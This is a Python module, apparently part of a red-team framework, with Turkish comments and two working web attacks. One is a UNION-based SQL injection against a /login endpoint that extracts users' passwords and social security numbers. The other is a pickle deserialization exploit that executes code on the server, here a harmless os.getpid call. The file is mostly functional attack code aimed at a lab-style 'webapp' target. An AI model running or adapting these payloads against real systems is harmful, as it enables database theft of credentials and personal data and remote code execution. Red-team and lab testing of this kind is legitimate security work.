"""redteam/web_attacks.py - Web hedefine karsi SQLi DB-dump ve deser RCE."""
from __future__ import annotations

import base64
import os
import pickle
import re
from typing import Dict

import requests

from .base import Attack, AttackResult, Step


class SqliDbDump(Attack):
    id = "sqli-dump"
    name = "SQL Injection -> veritabani dokumu (DB compromise)"
    tier = "A"
    treatment = "CANLI"
    desc = ("UNION-tabanli SQLi ile login sorgusundan tum kullanici "
            "parolalarini/SSN'lerini disari cikarir.")

    def run(self, targets: Dict[str, str]) -> AttackResult:
        base = targets["webapp"]
        r = AttackResult(self.name, False)
        # /login sorgusu: SELECT id, username, role FROM users WHERE username='X' AND password='Y'
        # 3 sutun -> UNION SELECT id, password, ssn
        for user in ["admin", "alice", "bob"]:
            payload = ("' UNION SELECT id, password, ssn FROM users "
                       "WHERE username='{}' -- ".format(user))
            resp = requests.post(base + "/login",
                                 data={"username": payload, "password": "x"},
                                 timeout=6)
            m = re.search(r"Hosgeldin (.*?) \(role=(.*?)\)", resp.text)
            if m:
                pw, ssn = m.group(1), m.group(2)
                r.loot.append("{u} -> parola='{p}' ssn='{s}'".format(
                    u=user, p=pw, s=ssn))
                r.steps.append(Step("Kayit cikarildi",
                                    "{u}: parola+ssn UNION-SQLi ile alindi".format(u=user)))
        r.success = bool(r.loot)
        r.note = "{n} kullanici kaydi veritabanindan cikarildi.".format(n=len(r.loot))
        return r


class DeserRce(Attack):
    id = "deser-rce"
    name = "Insecure Deserialization -> kod calistirma (RCE kaniti)"
    tier = "B"
    treatment = "CANLI"
    desc = ("pickle ucuna ozel nesne gonderip sunucuda ZARARSIZ bir cagri "
            "(os.getpid) calistirir -> RCE kaniti.")

    def run(self, targets: Dict[str, str]) -> AttackResult:
        base = targets["webapp"]
        r = AttackResult(self.name, False)

        class Proof:
            def __reduce__(self):
                # Zararsiz kanit: sunucuda os.getpid() calistir.
                return (os.getpid, ())

        blob = base64.b64encode(pickle.dumps(Proof()))
        resp = requests.post(base + "/deserialize", data=blob, timeout=6)
        if "deserialized:" in resp.text:
            r.loot.append("Sunucuda calisan kod ciktisi (pid): "
                          + resp.text.split("deserialized:")[-1].strip()[:40])
            r.steps.append(Step("RCE kaniti",
                                "Saldirganin nesnesi sunucuda calisti (os.getpid)."))
            r.success = True
            r.note = "Guvenilmeyen pickle -> uzaktan kod calistirma dogrulandi."
        else:
            r.note = "Deserialization calismadi."
        return r
